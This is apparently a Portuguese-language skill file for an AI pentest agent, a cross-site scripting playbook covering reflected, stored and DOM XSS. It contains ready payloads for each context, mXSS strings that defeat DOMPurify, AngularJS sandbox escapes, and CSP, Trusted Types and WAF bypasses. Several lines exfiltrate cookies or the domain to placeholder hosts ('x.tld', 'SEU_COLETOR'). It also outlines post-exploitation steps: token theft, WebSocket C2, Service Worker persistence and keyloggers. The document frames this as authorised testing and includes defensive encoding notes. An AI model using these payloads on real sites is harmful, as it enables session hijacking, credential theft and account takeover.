---
name: xss
description: Cross-site scripting refletido, armazenado e DOM-based, com triagem de contexto por sink, payload minimo por contexto, mXSS, blind XSS e quebra de CSP/Trusted Types/DOMPurify
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
---

# XSS

> Uso autorizado apenas. Nada aqui vale fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo, voce para.

## Quando usar
XSS nasce em qualquer string que o usuario controla e que chega a um ponto de render sem estar codificada de forma estrita para aquele sink exato. O bug sobrevive ate hoje porque as bordas entre contexto, parser e framework sao baguncadas: o que e seguro no corpo do HTML explode dentro de um atributo, e o que o auto-escaping do framework cobre nao e o que o `innerHTML` cru cobre. Regra operacional: todo dado e hostil ate estar codificado para o sink certo e protegido por politica de runtime (CSP, Trusted Types). Enquanto nao estiver, eu assumo que executa.

Use esta skill sempre que houver reflexo de input na resposta, campo persistido que volta renderizado, ou JavaScript client-side que le fonte controlavel e joga em sink perigoso. Tambem use quando o alvo depende de sanitizer (DOMPurify, bleach, sanitize-html) ou CSP como unica defesa: esses sao os casos que rendem bypass bonito.

## Pré-requisitos / escopo
- Engajamento com escopo e autorizacao validos (``anubis.guard.scope``). O alvo
  tem que estar in-scope antes de qualquer comando. Sem isso, nao roda.
- Sandbox ativo e proxy de evidencia (Burp/mitmproxy) de pe para capturar cada par
  request/response verbatim.
- Perfil de ruido e budget definidos (``quiet``/``balanced``/``aggressive``). Em
  `quiet` eu uso marcador unico nao executavel primeiro (ex: `anubisXYZ123`) para
  achar o reflexo antes de disparar payload ativo.
- Para blind/stored, um coletor OAST proprio no ar (XSS Hunter self-hosted,
  interactsh, ou webhook controlado) antes de plantar qualquer payload.

## Procedimento
Quem decide a exploracao e o par contexto + sink, nao a forca bruta de wordlist. O trabalho comeca rastreando a fonte (URL/query/hash, `document.referrer`, `postMessage`, `localStorage`/`sessionStorage`, `IndexedDB`, JSON vindo do servidor, nome de arquivo, header refletido) ate onde ela aterrissa, classificando o contexto de render (corpo HTML, valor de atributo, atributo de URL, bloco `<script>`, event handler inline, contexto eval-like em JS, CSS, SVG/MathML) e so entao montando o payload minimo daquele contexto. Payload curto com evidencia forte vale mais que catalogo despejado as cegas, e faz menos barulho.

Ordem pratica que eu sigo: (1) injeto marcador neutro e vejo onde ele aparece e quantas vezes; (2) para cada reflexo, identifico o contexto olhando o que vem antes e depois do marcador no HTML/JS bruto da resposta; (3) testo quais metacaracteres daquele contexto sobrevivem (`< > " ' \` / espaco / template literal), isso me diz se escapo do contexto ou nao; (4) monto o payload minimo que escapa e executa; (5) provo impacto alem do `alert(1)`.

### Superficie

Tipos: refletido, armazenado e DOM-based, em shell web, mobile (WebView) e desktop (Electron, onde XSS vira RCE se `nodeIntegration` estiver ligado ou `contextIsolation` desligado). Contextos de render: HTML, atributo, URL, JS, CSS, SVG/MathML, Markdown, PDF. Frameworks com sink proprio: React, Vue, Angular, Svelte, template engine, SSR/ISR. Defesas a contornar: CSP, Trusted Types, DOMPurify, auto-escaping de framework, WAF.

Pontos de injecao no servidor: template (Jinja2, EJS, Handlebars, Thymeleaf, Twig), framework SSR, renderer de email/PDF, mensagem de erro que ecoa input. No cliente: `innerHTML`/`outerHTML`/`insertAdjacentHTML`, template literal jogado no DOM, `dangerouslySetInnerHTML`, `v-html`, `$sce.trustAsHtml`, `{@html}` do Svelte, `document.write`, `jQuery.html()`/`$(...)` com seletor controlado, `Element.setAttribute` em atributo perigoso. Via URL/DOM: `location.hash`/`location.search`, `document.referrer`, `base href`, atributo `data-*`. Via evento: `onerror`/`onload`/`onfocus`/`onclick`/`onpointerover` e handler `javascript:`. Cross-contexto: `postMessage` sem checagem de origin, WebSocket, Web/Service Worker, `localStorage`/`sessionStorage`/`IndexedDB`. Via arquivo: nome, metadado EXIF, conteudo de SVG/XML/HTML enviado em upload.

Ferramental que eu encaixo aqui: `dalfox` para fuzzing de reflexo com deteccao de contexto, `kxss`/`Gxss` para triagem rapida de parametros refletidos que nao escapam metacaracteres, Burp com extensao de deteccao de DOM (DOM Invader) para rastrear fonte-sink no cliente, e grep manual no bundle JS (`gf xss`, ou busca por `innerHTML`, `eval`, `document.write`) para achar sink DOM.

### Codificacao por contexto

A codificacao certa depende do contexto exato. Nunca assuma que uma funcao de escape serve para todos:

- **Texto no corpo HTML:** codifique `< > & " '` para entidades. Aqui `&lt;script&gt;` nao executa.
- **Valor de atributo:** codifique `" ' < > &` e mantenha o atributo entre aspas. Atributo sem aspas e brecha: qualquer espaco ja fecha o valor.
- **URL em `href`/`src`/`action`:** valide o esquema por allowlist (https, mailto, tel) e proiba `javascript:`, `data:`, `vbscript:`. Codificar `<>` nao impede `javascript:alert(1)`.
- **String dentro de `<script>`:** escape aspas, backslash e quebra de linha; prefira serializar com `JSON.stringify` do lado do servidor. Cuidado com a sequencia `</script>` dentro de string, que fecha o bloco antes do parser JS rodar.
- **CSS:** evite injetar em `style`; `url()` e `expression()` (IE legado) e `@import` sao vetores de exfiltracao e, em alguns engines, de execucao.
- **SVG/MathML:** trate como conteudo ativo. Varias tags executam via `onload`, `onbegin` de animacao (`<animate>`, `<set>`) ou `<script>` embutido no proprio SVG.

### Classes de bug

**DOM-based.** Fonte controlavel (`location.*`, `document.referrer`, `postMessage`, storage, mensagem de service worker) chega a sink perigoso (`innerHTML`, `document.write`, `setAttribute` em atributo ativo, `setTimeout`/`setInterval` com string, `eval`/`Function`, `new Worker` com blob, `location` com `javascript:`). Padrao vulneravel classico:
```javascript
const q = new URLSearchParams(location.search).get('q');
results.innerHTML = `<li>${q}</li>`;
```
Exploit: `?q=<img src=x onerror=fetch('//x.tld/'+document.domain)>`

Nota de parser que todo mundo esquece: HTML inserido via `innerHTML` nao executa `<script>` (o parser de innerHTML pula o script), por isso o padrao e `<img onerror>`, `<svg onload>` ou `<iframe srcdoc>`. Ja `document.write` executa `<script>` normalmente. Para hash (`#`), lembre que fragmento nao vai ao servidor, entao WAF e log de servidor nao veem o payload, otimo para `quiet`.

**mXSS (mutation XSS).** Abuse o reparo que o parser faz para transformar marcacao de aparencia inofensiva, que passa pelo sanitizer, em codigo executavel depois que o browser re-serializa o DOM. Esse e o vetor que quebra DOMPurify quando a versao esta velha ou mal configurada:
```html
<noscript><p title="</noscript><img src=x onerror=alert(1)>
<form><button formaction=javascript:alert(1)>
<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>
<svg></p><style><a id="</style><img src=x onerror=alert(1)>
```
A mecanica: o sanitizer ve uma arvore; o browser, ao reparsear, muta os limites de `foreignObject`/`mtext`/`style`/template, e o que estava inerte vira atributo de evento vivo. Confirme sempre a versao do DOMPurify e teste o payload de mutacao antes de cravar que o sanitizer e seguro.

**Injecao de template client-side (CSTI).** Engine que avalia expressao no cliente (AngularJS legado, helper de Handlebars, template de lodash/Vue mal usado) permite sandbox escape:
```
{{constructor.constructor('fetch(`//x.tld?c=`+document.cookie)')()}}
{{$on.constructor('alert(1)')()}}
```
Em AngularJS 1.x cada versao teve bypass de sandbox proprio; identifique a versao (`angular.version`) e use o gadget correspondente. Vue com `v-html` ou template compilado em runtime sobre input e o equivalente moderno.

**Quebra de CSP.** Politica fraca abre caminho mesmo com a tag refletida bloqueada. Procure por: ausencia de nonce/hash com `unsafe-inline`, wildcard em `script-src` (`*`, `https:`, ou um CDN que hospeda lib com gadget), `data:`/`blob:` permitidos, `unsafe-eval` ligado, `object-src` nao travado, falta de `base-uri 'none'` (permite injetar `<base>` e reapontar script relativo), e JSONP endpoint ou gadget de script (Angular, inclusao de lib que expoe `Function`) dentro de uma origem allowlistada. Import map frouxo e import dinamico de modulo com origem permitida tambem servem. Ferramenta: Google CSP Evaluator para ler a politica rapido, e a base de gadgets conhecida por biblioteca.

**Quebra de Trusted Types.** Quando TT esta ligado, procure politica customizada permissiva que devolve string sem sanitizar de verdade, politica `default` fraca, ou sink que TT nao cobre (CSS, `location`/handler de URL, `Element.setAttribute` de atributo de evento), por onde pivotar sem violar a policy.

**Bypass de WAF.** Alternancia de caixa (`<ScRiPt>`), tags/eventos menos conhecidos (`<details open ontoggle=...>`, `<xss id=x tabindex=1 onactivate=...>`), encoding HTML parcial, quebra de keyword com comentario, uso de `eval(atob(...))` para esconder a string, e handler de evento raro que o WAF nao lista. Nao brigue com assinatura: troque o contexto.

### Payloads por contexto

Minimo que escapa cada contexto:

- Corpo HTML: `<svg onload=alert(1)>` ou `<img src=x onerror=alert(1)>`
- Atributo com aspas: `" autofocus onfocus=alert(1) x="`
- Atributo sem aspas: `onmouseover=alert(1) ` (espaco ja encerra o valor)
- String JS entre aspas duplas: `"-alert(1)-"` ou `";alert(1);//`
- Dentro de `<script>` por fechamento de tag: `</script><svg onload=alert(1)>`
- URL (`href`/`src`): `javascript:alert(1)` ou `data:text/html,<script>alert(1)</script>`
- Template literal JS: `${alert(1)}`

Polyglot util para disparar em varios contextos de uma vez quando voce ainda nao sabe onde caiu:
```
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
```

### Por framework

React: sink primario `dangerouslySetInnerHTML`; secundarios sao `href`/`src` montados a partir de input (sem validacao de esquema vira `javascript:`) e injecao via `ref` com `innerHTML`. JSX escapa texto por padrao, entao mire nos escapes. Vue: `v-html` e binding dinamico de atributo (`:href`); mismatch de hidratacao em SSR pode reinterpretar conteudo. Angular (2+): `bypassSecurityTrust*` mal usado, binding de `[innerHTML]` com `DomSanitizer` relaxado; AngularJS 1.x e o caso de CSTI acima. Svelte: `{@html}` e atributo dinamico. Markdown/rich text: renderer costuma deixar HTML cru passar; teste `[x](javascript:alert(1))`, imagem com `onerror`, e exija sanitizacao pos-render com allowlist.

### Contextos especiais

Email: a maioria dos clientes tira `<script>` mas deixa CSS e conteudo remoto, entao nao presuma execucao de JS; o impacto costuma ser exfiltracao por imagem remota e spoofing de layout. PDF: engine pode executar JS em anotacao, link ou acao de formulario; teste `javascript:` em link e acao de submit (relevante quando o alvo gera PDF a partir de HTML do usuario). Upload: SVG ou HTML servido como `text/html` ou `image/svg+xml` executa inline; verifique `Content-Type`, `Content-Disposition: attachment` e `X-Content-Type-Options: nosniff`. Se o upload fica no mesmo dominio da sessao, um SVG com `<script>` e stored XSS direto.

### Blind e stored XSS

Quando o payload cai em painel administrativo, log, ticket, user-agent persistido ou qualquer lugar que voce nao ve renderizar, plante um payload que chama para casa:
```html
"><script src=//SEU_COLETOR/x.js></script>
<img src=x onerror="import('//SEU_COLETOR/p.js')">
```
Use XSS Hunter self-hosted ou coletor proprio que capture `document.cookie` (quando nao HttpOnly), `location`, DOM, screenshot e origin. Plante marcadores unicos por campo para saber exatamente qual entrada disparou e onde (ex: `blind-email-01`, `blind-ua-02`). Isso vira movimento lateral para dentro: XSS no painel do operador do alvo e account takeover de admin.

### Pos-exploracao

Exfiltracao de sessao e token (prefira `fetch`/XHR a beacon de imagem, carrega mais dado e e sincrono de controlar), C2 em tempo real por WebSocket com conjunto de comando estrito, persistencia por registro de Service Worker (sobrevive a fechar a aba e intercepta requests futuras) ou reinjecao via `localStorage`. Impacto adicional: hijack de role/privilegio, cadeia com CSRF para acao que muda estado, port scan interno por `fetch` com timing, keylogger no DOM, overlay de phishing de credencial no proprio dominio confiavel, e leitura de `localStorage`/`IndexedDB` com tokens de SPA. Em Electron, persiga execucao de node nativo. Mantenha tudo dentro do RoE e do minimo necessario para provar impacto.

### Validacao

1. Payload minimo mais o contexto exato (tipo de sink) com evidencia de DOM ou rede antes/depois.
2. Execucao cross-browser quando relevante, ou explicacao do comportamento especifico do parser (ex: por que a mutacao ocorre naquele engine).
3. Quebra das defesas declaradas (sanitizer com versao, CSP, Trusted Types) com prova concreta, nao suposicao.
4. Impacto alem do `alert`: dado acessado, acao executada em nome da vitima, persistencia obtida, token exfiltrado para coletor proprio.

### Falsos positivos

- Conteudo refletido codificado de forma segura para o contexto exato.
- CSP com nonce/hash, sem `unsafe-inline`/`unsafe-eval` e sem handler inline/de evento.
- Trusted Types aplicado em todos os sinks relevantes; DOMPurify em versao corrente com allowlist estrita de URI e sem bypass de mutacao reproduzivel.
- Contexto scriptavel desativado (sem passthrough de HTML, esquema de URL imposto por allowlist).
- `alert(1)` que so dispara no seu proprio browser via self-XSS que exige a vitima colar algo no console: sem vetor de entrega, nao e finding exploravel.

### Impacto

Hijack de sessao e roubo de credencial, account takeover por exfiltracao de token, cadeia com CSRF para acao que muda estado, distribuicao de malware e phishing em dominio confiavel, comprometimento persistente via Service Worker, e, em Electron com integracao de node, caminho ate RCE.

## Evidência a capturar
- Requisicao e resposta HTTP verbatim (par request/response do proxy), incluindo o
  trecho exato da resposta que mostra o reflexo no contexto.
- PoC minimo executavel e os passos exatos de reproducao (URL, campo, corpo).
- Resultado observado que prova o impacto: cookie/token exfiltrado para coletor
  proprio, acao executada, hit no OAST para blind, ou screenshot do DOM mutado.

## Saída esperada
Findings verificados (status ``verified``/``reproducible``) com severidade, CVSS,
classificacao OWASP, o tipo (refletido/armazenado/DOM), o contexto e o sink exatos, e
a evidencia vinculada.
